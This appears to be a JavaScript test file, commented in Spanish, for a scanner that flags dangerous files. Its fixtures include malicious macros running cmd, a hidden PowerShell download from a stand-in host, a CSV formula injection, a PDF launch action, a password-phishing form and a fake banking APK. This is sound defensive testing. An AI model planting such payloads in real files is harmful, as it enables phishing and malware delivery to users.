import assert from 'node:assert/strict'
import { Buffer } from 'node:buffer'
import { readFileSync } from 'node:fs'
import { describe, test } from 'node:test'
import { deflateSync } from 'node:zlib'
import { armarApk, armarDocx, armarExe, armarIso, armarMacros, armarOle, armarPdf, armarRar, armarTar, armarXlsx, armarZip, unir } from '../../eval/armarArchivos.js'
import CIFRADOS from '../../eval/datos/pdf_cifrados.json' with { type: 'json' }
import { inspeccionarArchivo, MOTIVO_APK_ARCHIVO, notaDeLoQueFalto } from './inspeccionArchivo.js'

const enBytes = (texto) => new TextEncoder().encode(texto)
const ver = (nombre, bytes, opciones) => inspeccionarArchivo({ nombre, bytes: typeof bytes === 'string' ? enBytes(bytes) : bytes }, opciones)
const ids = (leido) => leido.senales.map((senal) => senal.id)
const notaDe = (leido) => leido.senales.map((senal) => senal.texto).join(' ')

describe('lo que hace daño sale en rojo', () => {
  const casos = {
    'el archivo de prueba de los antivirus': ['eicar.com', 'X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*', 'arc_eicar'],
    'un programa disfrazado de PDF': ['factura.pdf', armarExe(), 'arc_no_coincide'],
    'un programa con doble terminación': ['comprobante.pdf.exe', armarExe(), 'arc_doble_extension'],
    'un nombre dado vuelta': ['factura\u202efdp.exe', armarExe(), 'arc_al_reves'],
    'una app por fuera del Play Store': ['MODO.apk', armarApk({ paquete: 'com.falsa' }), 'arc_apk'],
    'una app con el nombre de un zip': ['MODO.zip', armarApk({ paquete: 'com.falsa' }), 'arc_apk'],
    'un acceso directo': ['factura.lnk', unir(Uint8Array.of(0x4c, 0, 0, 0, 0x01, 0x14, 0x02, 0), new Uint8Array(80)), 'arc_acceso'],
    'un zip con un programa': ['fotos.zip', armarZip([{ nombre: 'foto.jpg.exe', datos: armarExe() }]), 'arc_adentro_malo'],
    'un zip adentro de otro zip': ['fotos.zip', armarZip([{ nombre: 'b.zip', datos: armarZip([{ nombre: 'virus.scr', datos: armarExe() }]) }]), 'arc_adentro_malo'],
    'un rar con un programa': ['fotos.rar', armarRar([{ nombre: 'foto.scr' }]), 'arc_adentro_malo'],
    'un tar con un programa': ['fotos.tar', armarTar([{ nombre: 'foto.exe', datos: armarExe() }]), 'arc_adentro_malo'],
    'una imagen de disco con un programa': ['factura.iso', armarIso([{ nombre: 'FACTURA.EXE', datos: armarExe() }]), 'arc_adentro_malo'],
    'un documento con macros malas': ['factura.docm', armarDocx('Factura', { macros: 'Sub AutoOpen()\r\nShell "cmd /c calc"\r\nEnd Sub' }), 'arc_macros_malas'],
    'una página que pide la clave': ['banco.html', '<html><body>Banco Galicia<form action="https://x.example.com"><input type="password" name="clave"></form></body></html>', 'arc_pagina_clave'],
    'una lista de órdenes': ['factura.vbs', 'CreateObject("WScript.Shell").Run "powershell -w hidden iwr http://example.com/a.exe"', 'arc_script'],
    'una planilla de texto con una orden': ['datos.csv', 'nombre;total\n=cmd|\' /c calc\'!A1;1', 'arc_formula'],
    'un PDF que abre un programa': ['factura.pdf', armarPdf({ catalogo: '/OpenAction << /S /Launch /Win << /F (cmd.exe) >> >>' }), 'pdf_lanza'],
  }
  for (const [nombre, [archivo, bytes, esperada]] of Object.entries(casos)) {
    test(nombre, () => {
      const leido = ver(archivo, bytes)
      assert.ok(ids(leido).includes(esperada), ids(leido).join(', '))
      assert.equal(leido.nivel, 'rojo', `${archivo}: ${leido.puntuacion}`)
    })
  }
})

describe('lo que viene metido adentro de un documento', () => {
  const MACRO = 'Sub AutoOpen()\r\nShell "cmd /c calc"\r\nEnd Sub'
  const conAdentro = (nombre, datos) => armarZip([
    { nombre: '[Content_Types].xml', datos: '<Types/>' },
    { nombre: 'word/document.xml', datos: '<w:document><w:p><w:r><w:t>Hola</w:t></w:r></w:p></w:document>' },
    { nombre, datos },
  ])
  const paquete = (nombre, datos) => {
    const cabecera = unir(Uint8Array.of(2, 0), nombre, '\0', `C:\\${nombre}\0`, Uint8Array.of(0, 0, 3, 0, 4, 0, 0, 0), 'abc\0')
    const largo = new Uint8Array(4)
    new DataView(largo.buffer).setUint32(0, datos.length, true)
    return armarOle([{ ruta: '\u0001Ole10Native', datos: unir(new Uint8Array(4), cabecera, largo, datos) }])
  }

  test('una planilla con macros adentro de un Word', () => {
    const leido = ver('informe.docx', conAdentro('word/embeddings/Hoja.docm', armarDocx('Hola', { macros: MACRO })))
    assert.equal(leido.nivel, 'rojo')
    assert.ok(ids(leido).includes('arc_adentro_malo'))
    assert.deepEqual(leido.adentro.map((uno) => [uno.nombre, uno.nivel]), [['Hoja.docm', 'rojo']])
  })

  test('un PDF o un documento común adentro de un Word no asusta', () => {
    assert.equal(ver('informe.docx', conAdentro('word/embeddings/Hoja.xlsx', armarXlsx())).nivel, 'verde')
    assert.equal(ver('informe.docx', conAdentro('word/embeddings/oleObject1.bin', paquete('resumen.pdf', armarPdf()))).nivel, 'verde')
  })

  test('un archivo metido como objeto se abre y se mira', () => {
    const leido = ver('informe.docx', conAdentro('word/embeddings/oleObject1.bin', paquete('resumen.pdf', armarPdf({ catalogo: '/OpenAction << /S /Launch /Win << /F (cmd.exe) >> >>' }))))
    assert.equal(leido.nivel, 'rojo')
    assert.match(notaDe(leido), /resumen\.pdf/)
  })

  test('uno que no se puede abrir deja el documento en gris y dice cuál es', () => {
    const leido = ver('informe.docx', conAdentro('word/embeddings/oleObject1.bin', paquete('cosas.7z', Uint8Array.of(0x37, 0x7a, 0xbc, 0xaf, 0x27, 0x1c, 0, 4, 1, 2, 3))))
    assert.equal(leido.nivel, 'gris')
    assert.match(notaDeLoQueFalto(leido).texto, /cosas\.7z/)
  })

  test('un programa escondido en un documento, con cualquier nombre', () => {
    assert.equal(ver('informe.docx', conAdentro('word/media/foto.scr', armarExe())).nivel, 'rojo')
    assert.equal(ver('informe.docx', conAdentro('word/embeddings/hoja.bin', armarExe())).nivel, 'rojo')
  })

  test('las macros de un Word guardado como página web', () => {
    const activo = Buffer.from(unir('ActiveMime', new Uint8Array(40), new Uint8Array(deflateSync(armarMacros(MACRO))))).toString('base64')
    const guardado = `MIME-Version: 1.0\r\nContent-Type: multipart/related; boundary="x"\r\n\r\n--x\r\nContent-Type: text/html\r\n\r\n<html><body>Factura</body></html>\r\n--x\r\nContent-Type: application/x-mso\r\nContent-Transfer-Encoding: base64\r\n\r\n${activo}\r\n--x--\r\n`
    assert.ok(ids(ver('factura.doc', guardado)).includes('arc_macros_malas'))
    assert.equal(ver('factura.doc', guardado).nivel, 'rojo')
  })

  test('las macros de un documento de LibreOffice en un solo archivo', () => {
    const plano = '<?xml version="1.0"?><office:document xmlns:office="urn:x"><script:event-listener script:event-name="dom:load" xlink:href="vnd.sun.star.script:a"/><script:source-code>Sub Main\nShell("cmd /c calc")\nEnd Sub</script:source-code></office:document>'
    assert.equal(ver('factura.fodt', plano).nivel, 'rojo')
  })
})

describe('accesos directos y órdenes', () => {
  const FOTO = '[InternetShortcut]\r\nURL=https://www.argentina.gob.ar/\r\n'

  test('un acceso directo a un sitio dice cuál es, en Windows y en Mac', () => {
    assert.deepEqual(ver('a.url', FOTO).enlaces, ['https://www.argentina.gob.ar/'])
    assert.deepEqual(ver('a.webloc', '<?xml version="1.0"?><plist><dict><key>URL</key><string>https://www.argentina.gob.ar/</string></dict></plist>').enlaces, ['https://www.argentina.gob.ar/'])
    assert.deepEqual(ver('a.webloc', unir('bplist00', Uint8Array.of(0xd1, 1, 2, 0x53), 'URL', Uint8Array.of(0x5f, 0x10, 0x1d), 'https://www.argentina.gob.ar/', Uint8Array.of(8, 11, 15))).enlaces, ['https://www.argentina.gob.ar/'])
  })

  test('uno que se conecta a otra computadora con solo mostrar el ícono', () => {
    assert.ok(ids(ver('a.url', `${FOTO}IconFile=\\\\servidor.example.com\\a.ico\r\n`)).includes('arc_acceso_red'))
    assert.ok(!ids(ver('a.url', `${FOTO}IconFile=C:\\Windows\\a.ico\r\n`)).includes('arc_acceso_red'))
  })

  test('una lista de órdenes que no se llega a leer entera lo dice', () => {
    const orden = 'CreateObject("WScript.Shell").Run "powershell -w hidden"'
    assert.ok(ids(ver('a.vbs', `${"' relleno\r\n".repeat(200_000)}${orden}`)).includes('arc_orden_ejecuta'))
    assert.equal(ver('a.vbs', "' relleno\r\n".repeat(400_000)).ilegible, true)
  })
})

describe('lo común no asusta a nadie', () => {
  const foto = readFileSync(new URL('../../public/compartir.png', import.meta.url))
  const casos = {
    'una foto': ['foto.png', new Uint8Array(foto)],
    'un PDF': ['factura.pdf', armarPdf({ texto: 'Factura C\nTotal $ 85.000' })],
    'un documento': ['contrato.docx', armarDocx('Contrato')],
    'una planilla': ['gastos.xlsx', armarXlsx()],
    'un zip con fotos': ['fotos.zip', armarZip([{ nombre: 'a.png', datos: new Uint8Array(foto) }, { nombre: 'leeme.txt', datos: 'hola' }])],
    'una planilla de texto': ['lista.csv', 'nombre;saldo\nAna;-300\nBeto;=SUMA(B2:B3)'],
    'un texto': ['nota.txt', 'Comprar pan y leche'],
    'una página guardada': ['apunte.html', '<html><body><h1>Historia</h1></body></html>'],
    'un proyecto comprimido': ['proyecto.zip', armarZip([
      { nombre: 'app/package.json', datos: '{"name":"app"}' }, { nombre: 'app/index.html', datos: '<html></html>' },
      { nombre: 'app/README.md', datos: '# App' }, { nombre: 'app/main.js', datos: 'fetch("/api/datos").then(console.log)' },
    ])],
  }
  for (const [nombre, [archivo, bytes]] of Object.entries(casos)) {
    test(nombre, () => {
      const leido = ver(archivo, bytes)
      assert.equal(leido.nivel, 'verde', `${archivo}: ${ids(leido).join(', ')}`)
    })
  }
})

describe('lo que no se puede mirar no se da por bueno', () => {
  test('un zip con contraseña pide cuidado y muestra los nombres', () => {
    const leido = ver('factura.zip', armarZip([{ nombre: 'factura.pdf', datos: 'xxxxxxxxxxxxxxxx', cifrada: true, comprimir: false }]))
    assert.equal(leido.sinMirar, true)
    assert.equal(leido.nivel, 'amarillo')
    assert.deepEqual(leido.adentro.map((uno) => uno.nombre), ['factura.pdf'])
  })

  test('si adentro del zip con contraseña hay un programa, el nombre alcanza', () => {
    assert.equal(ver('factura.zip', armarZip([{ nombre: 'factura.exe', datos: 'xxxxxxxxxxxxxxxx', cifrada: true, comprimir: false }])).nivel, 'rojo')
  })

  const SIETE = Uint8Array.of(0x37, 0x7a, 0xbc, 0xaf, 0x27, 0x1c, 0, 4, 1, 2, 3)
  const envuelto = (nombre, datos, capas) => Array.from({ length: capas }).reduce((adentro, _, i) => armarZip([{ nombre: i ? `capa${i}.zip` : nombre, datos: adentro }]), datos)

  test('un comprimido de 7-Zip queda en gris, suelto o adentro de un zip, y dice cuál es', () => {
    assert.equal(ver('cosas.7z', SIETE).nivel, 'gris')
    const leido = ver('fotos.zip', armarZip([{ nombre: 'leeme.txt', datos: 'hola' }, { nombre: 'cosas.7z', datos: SIETE }]))
    assert.equal(leido.nivel, 'gris')
    assert.match(notaDeLoQueFalto(leido).texto, /cosas\.7z/)
  })

  test('un programa se encuentra aunque venga envuelto varias veces', () => {
    for (const capas of [1, 3, 5]) assert.equal(ver('fotos.zip', envuelto('foto.scr', armarExe(), capas)).nivel, 'rojo', `${capas}`)
  })

  test('con tantas capas que no llega al fondo, queda en gris y no en verde', () => {
    const leido = ver('fotos.zip', envuelto('foto.scr', armarExe(), 12))
    assert.equal(leido.nivel, 'gris')
    assert.equal(leido.sinMirar, true)
  })

  test('un comprimido cortado o con una parte rota', () => {
    const entero = armarZip([{ nombre: 'a.txt', datos: 'hola '.repeat(900) }, { nombre: 'b.txt', datos: 'chau '.repeat(900) }])
    assert.equal(ver('cosas.zip', entero).nivel, 'verde')
    assert.equal(ver('cosas.zip', entero.subarray(0, entero.length - 90)).nivel, 'gris')
    const roto = Uint8Array.from(entero)
    roto.fill(0xff, 36, 60)
    assert.equal(ver('cosas.zip', roto).nivel, 'gris')
  })

  test('un correo adentro de un zip no se abre, y lo dice', () => {
    const leido = ver('cosas.zip', armarZip([{ nombre: 'aviso.eml', datos: 'From: Ana <ana@example.com>\nTo: Beto <beto@example.com>\nSubject: hola\n\nchau' }]))
    assert.equal(leido.nivel, 'gris')
    assert.match(notaDeLoQueFalto(leido).texto, /aviso\.eml/)
  })

  test('un PDF que pide la contraseña, suelto o en un zip', () => {
    const cerrados = Object.entries(CIFRADOS.archivos).filter(([nombre]) => nombre.endsWith('con contraseña'))
    assert.ok(cerrados.length >= 2)
    for (const [nombre, texto] of cerrados) {
      const bytes = new Uint8Array(Buffer.from(texto, 'base64'))
      assert.equal(ver('resumen.pdf', bytes).sinMirar, true, nombre)
      assert.notEqual(ver('cosas.zip', armarZip([{ nombre: 'resumen.pdf', datos: bytes }])).nivel, 'verde', nombre)
    }
  })

  test('los videos grandes de un zip no lo dejan en gris', () => {
    const video = unir(new Uint8Array(4), 'ftypisom', new Uint8Array(24_000_000))
    const partes = [1, 2, 3].map((numero) => ({ nombre: `video${numero}.mp4`, datos: video, comprimir: false }))
    assert.equal(ver('videos.zip', armarZip(partes)).nivel, 'verde')
  })

  test('uno armado para trabar el equipo termina rápido', () => {
    const cero = new Uint8Array(3_000_000)
    const base = armarZip(Array.from({ length: 12 }, (_, i) => ({ nombre: `${i}.bin`, datos: cero })))
    const anidado = [1, 2].reduce((adentro) => armarZip(Array.from({ length: 12 }, (_, i) => ({ nombre: `${i}.zip`, datos: adentro }))), base)
    const inicio = performance.now()
    const leido = ver('fotos.zip', anidado)
    assert.ok(performance.now() - inicio < 6000, `${Math.round(performance.now() - inicio)} ms`)
    assert.notEqual(leido.nivel, 'verde')
  })
})

describe('según cómo llega', () => {
  test('un programa que bajaste vos es precaución; el que te mandan, peligro', () => {
    const instalador = armarExe({ firmado: true })
    assert.equal(ver('instalador.exe', instalador).nivel, 'amarillo')
    assert.equal(ver('instalador.exe', instalador, { contexto: 'correo' }).nivel, 'rojo')
  })

  test('sin el contenido, decide por el nombre', () => {
    assert.equal(inspeccionarArchivo({ nombre: 'factura.exe' }, { contexto: 'correo' }).nivel, 'rojo')
    assert.equal(inspeccionarArchivo({ nombre: 'MODO.apk' }, { contexto: 'correo' }).senales[0].texto, MOTIVO_APK_ARCHIVO)
    assert.equal(inspeccionarArchivo({ nombre: 'factura.pdf' }, { contexto: 'correo' }).puntuacion, 0)
  })
})

test('una app que lee los SMS y controla la pantalla explica por qué es peligrosa', () => {
  const leido = ver('BancoSeguro.apk', armarApk({ paquete: 'com.banco.falso', version: '2.0', permisos: ['android.permission.READ_SMS'], servicios: ['android.permission.BIND_ACCESSIBILITY_SERVICE'] }))
  assert.deepEqual(leido.app, { paquete: 'com.banco.falso', version: '2.0' })
  assert.ok(ids(leido).includes('arc_apk_accesibilidad'))
  assert.ok(ids(leido).includes('arc_apk_sms'))
})

test('cualquier basura termina sin fallar', () => {
  for (const nombre of ['a.pdf', 'a.docx', 'a.zip', 'a.exe', 'a.rtf', 'a.html', 'a.msg', 'a.iso', 'a.apk', 'a.lnk', 'a', '']) {
    for (const largo of [0, 1, 5, 40, 700]) {
      const bytes = Uint8Array.from({ length: largo }, (_, i) => (i * 73 + largo) & 0xff)
      assert.doesNotThrow(() => ver(nombre, bytes), `${nombre} ${largo}`)
    }
  }
  const cortados = [armarPdf(), armarDocx('x'), armarIso([{ nombre: 'A.EXE', datos: 'x' }]), armarRar([{ nombre: 'a.exe' }]), armarApk()]
  for (const entero of cortados) {
    for (const parte of [0.2, 0.5, 0.8, 0.95]) assert.doesNotThrow(() => ver('cortado', entero.subarray(0, Math.floor(entero.length * parte))))
  }
})
